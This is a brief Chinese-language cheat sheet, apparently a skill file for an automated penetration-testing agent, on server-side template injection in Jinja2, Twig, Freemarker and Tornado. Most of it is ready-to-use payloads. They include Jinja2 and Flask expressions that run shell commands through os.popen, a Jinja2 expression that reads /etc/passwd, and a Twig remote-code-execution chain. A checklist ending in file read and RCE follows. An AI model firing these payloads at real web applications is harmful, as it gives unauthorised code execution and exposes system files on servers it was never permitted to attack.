---
tags: web,ssti,template injection,jinja2,twig
tools: exploit_templates, network_tool, execute_shell_command
---

# SSTI 模板注入

SSTI 检测: {{7*7}} 输出 49 表示 Jinja2/Twig; ${7*7} 输出 49 表示 Freemarker; #{{7*7}} 输出 49 表示 Tornado. Jinja2 RCE: {{config.__class__.__init__.__globals__['os'].popen('id').read()}}. Jinja2 读文件: {{config.__class__.__init__.__globals__['__builtins__']['open']('/etc/passwd').read()}}. Twig RCE: {{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}. Flask SSTI 常用: {{lipsum.__globals__['os'].popen('id').read()}}.

## Checklist

1. 检测注入点; 2. 确认模板引擎; 3. 探测可用对象; 4. 寻找通往 os 模块的路径; 5. 读文件 / RCE